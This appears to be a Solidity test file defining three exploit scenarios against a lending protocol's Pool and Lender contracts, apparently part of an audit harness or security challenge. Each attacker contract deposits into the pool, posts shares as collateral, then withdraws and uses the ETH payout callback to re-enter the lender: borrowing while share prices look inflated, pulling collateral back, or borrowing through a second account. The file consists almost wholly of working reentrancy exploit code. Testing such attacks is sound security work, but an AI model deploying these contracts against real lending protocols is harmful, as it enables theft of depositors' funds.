// SPDX-License-Identifier: MIT
pragma solidity ^0.8.20;

import {Scenario} from "./Scenario.sol";
import {Pool} from "../src/Pool.sol";
import {Lender} from "../src/Lender.sol";

/// Puts the collateral up beforehand, so that no shares move while the pool is paying.
contract CollateralFirst is Scenario {
    function exploit() internal override {
        Early early = new Early(pool, lender);
        early.run{value: 30 ether}();
    }
}

contract Early {
    Pool immutable pool;
    Lender immutable lender;
    bool private armed;

    constructor(Pool pool_, Lender lender_) {
        pool = pool_;
        lender = lender_;
    }

    function run() external payable {
        pool.deposit{value: msg.value}();
        pool.approve(address(lender), 10 ether);
        lender.addCollateral(10 ether);
        armed = true;
        pool.withdraw(20 ether);
        payable(msg.sender).transfer(address(this).balance);
    }

    receive() external payable {
        if (!armed) return;
        armed = false;
        lender.borrow(lender.limitOf(address(this)));
    }
}

/// Borrows honestly, and takes collateral back while a share looks dearer than it is.
contract TakeItBack is Scenario {
    function exploit() internal override {
        Returner returner = new Returner(pool, lender);
        returner.run{value: 30 ether}();
    }
}

contract Returner {
    Pool immutable pool;
    Lender immutable lender;
    bool private armed;

    constructor(Pool pool_, Lender lender_) {
        pool = pool_;
        lender = lender_;
    }

    function run() external payable {
        pool.deposit{value: msg.value}();
        pool.approve(address(lender), 12 ether);
        lender.addCollateral(12 ether);
        lender.borrow(lender.limitOf(address(this)));
        armed = true;
        pool.withdraw(18 ether);
        pool.withdraw(pool.balanceOf(address(this)));
        payable(msg.sender).transfer(address(this).balance);
    }

    receive() external payable {
        if (!armed) return;
        armed = false;
        uint256 needed = lender.debtOf(address(this)) * 100 / 80 * 1e18 / pool.pricePerShare() + 1;
        lender.removeCollateral(lender.collateralOf(address(this)) - needed);
    }
}

/// Lets another account do the borrowing, so that the one being paid is not the borrower.
contract ThroughAFriend is Scenario {
    function exploit() internal override {
        Friend friend = new Friend(pool, lender);
        Payee payee = new Payee(pool, friend);
        payee.run{value: 30 ether}();
    }
}

contract Payee {
    Pool immutable pool;
    Friend immutable friend;
    bool private armed;

    constructor(Pool pool_, Friend friend_) {
        pool = pool_;
        friend = friend_;
    }

    function run() external payable {
        pool.deposit{value: msg.value}();
        pool.transfer(address(friend), 10 ether);
        friend.put();
        armed = true;
        pool.withdraw(20 ether);
        payable(msg.sender).transfer(address(this).balance);
    }

    receive() external payable {
        if (!armed) return;
        armed = false;
        friend.borrow();
    }
}

contract Friend {
    Pool immutable pool;
    Lender immutable lender;

    constructor(Pool pool_, Lender lender_) {
        pool = pool_;
        lender = lender_;
    }

    function put() external {
        pool.approve(address(lender), 10 ether);
        lender.addCollateral(10 ether);
    }

    function borrow() external {
        lender.borrow(lender.limitOf(address(this)));
        (bool ok,) = msg.sender.call{value: address(this).balance}("");
        require(ok);
    }

    receive() external payable {}
}
